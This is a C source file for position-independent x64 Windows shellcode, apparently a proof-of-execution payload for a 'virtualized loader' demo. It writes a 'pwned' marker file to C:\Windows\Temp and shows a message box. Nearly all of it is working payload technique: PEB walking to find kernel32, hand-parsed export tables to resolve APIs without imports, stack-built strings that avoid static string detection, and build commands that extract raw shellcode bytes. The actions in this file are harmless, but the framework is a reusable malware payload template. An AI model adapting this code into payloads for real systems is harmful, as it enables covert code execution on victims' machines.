/* vload_msgbox.c - PIC x64 shellcode for the virtualized-loader demo.
 *
 * 1. writes the marker file C:\Windows\Temp\vload_pwned.txt
 * 2. pops MessageBoxA (visible with an interactive desktop; in session 0
 *    the thread blocks in the modal loop - proof via the marker file)
 *
 * No CRT, no imports: PEB walk -> kernel32, export-table parse ->
 * GetProcAddress/LoadLibraryA -> CreateFileA/WriteFile/CloseHandle +
 * MessageBoxA (user32). Everything stays in .text (stack strings,
 * entry() is the first function in the image).
 *
 * Build:
 *   x86_64-w64-mingw32-gcc -c -Os -fno-stack-protector \
 *     -fno-asynchronous-unwind-tables -fno-ident -nostdlib vload_msgbox.c \
 *     -o vload.o
 *   objcopy -O binary --only-section=.text vload.o sc.bin
 */

typedef unsigned long long u64;
typedef unsigned int u32;
typedef unsigned short u16;

#define GENERIC_WRITE       0x40000000
#define CREATE_ALWAYS       2

/* ---- helpers ---- */

static u64 find_kernel32_robust(void);
static void *get_export(u64 base, const char *name);

/* ---- entry: offset 0 of the image ---- */

void entry(void) {
    u64 k32;
    void *gpa;
    void *lla;
    u64 user32;
    char s_path[32];
    char s_text[27];
    char s_title[24];
    char s_gpa[15];
    char s_lla[13];
    char s_user32[11];
    char s_mb[12];
    char s_cfa[12];
    char s_wf[10];
    char s_ch[12];
    int i;

    s_path[0]='C'; s_path[1]=':'; s_path[2]=92; s_path[3]='W'; s_path[4]='i';
    s_path[5]='n'; s_path[6]='d'; s_path[7]='o'; s_path[8]='w'; s_path[9]='s';
    s_path[10]=92; s_path[11]='T'; s_path[12]='e'; s_path[13]='m';
    s_path[14]='p'; s_path[15]=92; s_path[16]='v'; s_path[17]='l';
    s_path[18]='o'; s_path[19]='a'; s_path[20]='d'; s_path[21]='_';
    s_path[22]='p'; s_path[23]='w'; s_path[24]='n'; s_path[25]='e';
    s_path[26]='d'; s_path[27]='.'; s_path[28]='t'; s_path[29]='x';
    s_path[30]='t'; s_path[31]=0;

    s_text[0]='v'; s_text[1]='l'; s_text[2]='o'; s_text[3]='a'; s_text[4]='d';
    s_text[5]=':'; s_text[6]=' '; s_text[7]='s'; s_text[8]='h'; s_text[9]='e';
    s_text[10]='l'; s_text[11]='l'; s_text[12]='c'; s_text[13]='o';
    s_text[14]='d'; s_text[15]='e'; s_text[16]=' '; s_text[17]='e';
    s_text[18]='x'; s_text[19]='e'; s_text[20]='c'; s_text[21]='u';
    s_text[22]='t'; s_text[23]='e'; s_text[24]='d'; s_text[25]=0;
    s_text[26]=0;

    s_title[0]='c'; s_title[1]='u'; s_title[2]='b'; s_title[3]='e'; s_title[4]='r';
    s_title[5]=' '; s_title[6]='v'; s_title[7]='i'; s_title[8]='r';
    s_title[9]='t'; s_title[10]='u'; s_title[11]='a'; s_title[12]='l';
    s_title[13]='i'; s_title[14]='z'; s_title[15]='e'; s_title[16]='d';
    s_title[17]=' '; s_title[18]='l'; s_title[19]='o'; s_title[20]='a';
    s_title[21]='d'; s_title[22]='e'; s_title[23]=0;

    s_gpa[0]='G'; s_gpa[1]='e'; s_gpa[2]='t'; s_gpa[3]='P'; s_gpa[4]='r';
    s_gpa[5]='o'; s_gpa[6]='c'; s_gpa[7]='A'; s_gpa[8]='d'; s_gpa[9]='d';
    s_gpa[10]='r'; s_gpa[11]='e'; s_gpa[12]='s'; s_gpa[13]='s'; s_gpa[14]=0;

    s_lla[0]='L'; s_lla[1]='o'; s_lla[2]='a'; s_lla[3]='d'; s_lla[4]='L';
    s_lla[5]='i'; s_lla[6]='b'; s_lla[7]='r'; s_lla[8]='a'; s_lla[9]='r';
    s_lla[10]='y'; s_lla[11]='A'; s_lla[12]=0;

    s_user32[0]='u'; s_user32[1]='s'; s_user32[2]='e'; s_user32[3]='r';
    s_user32[4]='3'; s_user32[5]='2'; s_user32[6]='.'; s_user32[7]='d';
    s_user32[8]='l'; s_user32[9]='l'; s_user32[10]=0;

    s_mb[0]='M'; s_mb[1]='e'; s_mb[2]='s'; s_mb[3]='s'; s_mb[4]='a'; s_mb[5]='g';
    s_mb[6]='e'; s_mb[7]='B'; s_mb[8]='o'; s_mb[9]='x'; s_mb[10]='A'; s_mb[11]=0;

    s_cfa[0]='C'; s_cfa[1]='r'; s_cfa[2]='e'; s_cfa[3]='a'; s_cfa[4]='t';
    s_cfa[5]='e'; s_cfa[6]='F'; s_cfa[7]='i'; s_cfa[8]='l'; s_cfa[9]='e';
    s_cfa[10]='A'; s_cfa[11]=0;

    s_wf[0]='W'; s_wf[1]='r'; s_wf[2]='i'; s_wf[3]='t'; s_wf[4]='e'; s_wf[5]='F';
    s_wf[6]='i'; s_wf[7]='l'; s_wf[8]='e'; s_wf[9]=0;

    s_ch[0]='C'; s_ch[1]='l'; s_ch[2]='o'; s_ch[3]='s'; s_ch[4]='e'; s_ch[5]='H';
    s_ch[6]='a'; s_ch[7]='n'; s_ch[8]='d'; s_ch[9]='l'; s_ch[10]='e'; s_ch[11]=0;

    k32 = find_kernel32_robust();
    if (k32 == 0) return;
    gpa = get_export(k32, s_gpa);
    lla = get_export(k32, s_lla);
    if (gpa == 0 || lla == 0) return;

    /* 1. marker file (proof for headless hosts) */
    {
        u64 (*pCFA)(const char *, u32, u32, u64, u32, u32, u64) =
            (u64 (*)(const char *, u32, u32, u64, u32, u32, u64))get_export(k32, s_cfa);
        int (*pWF)(u64, const void *, u32, u32 *, u64) =
            (int (*)(u64, const void *, u32, u32 *, u64))get_export(k32, s_wf);
        int (*pCH)(u64) = (int (*)(u64))get_export(k32, s_ch);
        if (pCFA && pWF && pCH) {
            u32 written = 0;
            u64 h = pCFA(s_path, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0x80, 0);
            if (h) {
                pWF(h, s_text, 26, &written, 0);
                pCH(h);
            }
        }
    }

    /* 2. the popup */
    {
        u64 (*pLLA)(const char *) = (u64 (*)(const char *))lla;
        u64 (*pGPA)(u64, const char *) = (u64 (*)(u64, const char *))gpa;
        user32 = pLLA(s_user32);
        if (user32) {
            int (*pMB)(u64, const char *, const char *, u32) =
                (int (*)(u64, const char *, const char *, u32))pGPA(user32, s_mb);
            if (pMB) {
                pMB(0, s_text, s_title, 0);
            }
        }
    }
    (void)i;
}

/* ---- implementations ---- */

static u64 find_kernel32_robust(void) {
    u64 peb, ldr, link, entry_, namebuf, base;
    u16 len;
    int i, k, ok;
    unsigned short want[6];
    unsigned short *w;
    unsigned short c;
    want[0] = 'k'; want[1] = 'e'; want[2] = 'r';
    want[3] = 'n'; want[4] = 'e'; want[5] = 'l';
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(peb));
    ldr = *(u64 *)(peb + 0x18);
    link = *(u64 *)(ldr + 0x20);        /* InMemoryOrderModuleList.Flink */
    for (i = 0; i < 16; i++) {
        entry_ = link - 0x10;           /* LDR_DATA_TABLE_ENTRY          */
        len = *(u16 *)(entry_ + 0x58);  /* BaseDllName.Length            */
        namebuf = *(u64 *)(entry_ + 0x60);
        base = *(u64 *)(entry_ + 0x30); /* DllBase                       */
        if (len == 24 && namebuf != 0) {
            w = (unsigned short *)namebuf;
            ok = 1;
            for (k = 0; k < 6; k++) {
                c = w[k];
                if (c >= 'A' && c <= 'Z') c = c + 32;
                if (c != want[k]) { ok = 0; break; }
            }
            if (ok) return base;
        }
        link = *(u64 *)link;
        if (link == 0) break;
    }
    return 0;
}

static void *get_export(u64 base, const char *name) {
    int e_lfanew = *(int *)(base + 0x3c);
    u64 opt = base + e_lfanew + 0x18;
    u64 datadir = opt + 0x70;
    u32 exp_rva = *(u32 *)(datadir + 0x00);
    u64 exp = base + exp_rva;               /* IMAGE_EXPORT_DIRECTORY     */
    u32 nnames = *(u32 *)(exp + 0x18);      /* NumberOfNames              */
    u32 funcs_rva = *(u32 *)(exp + 0x1c);   /* AddressOfFunctions          */
    u32 names_rva = *(u32 *)(exp + 0x20);   /* AddressOfNames             */
    u32 ords_rva = *(u32 *)(exp + 0x24);    /* AddressOfNameOrdinals      */
    u32 *names = (u32 *)(base + names_rva);
    u32 *funcs = (u32 *)(base + funcs_rva);
    u16 *ords = (u16 *)(base + ords_rva);
    u32 i2, j;
    for (i2 = 0; i2 < nnames; i2++) {
        const char *en = (const char *)(base + names[i2]);
        j = 0;
        while (en[j] == name[j]) {
            if (en[j] == 0) {
                return (void *)(base + funcs[ords[i2]]);
            }
            j++;
        }
    }
    return (void *)0;
}
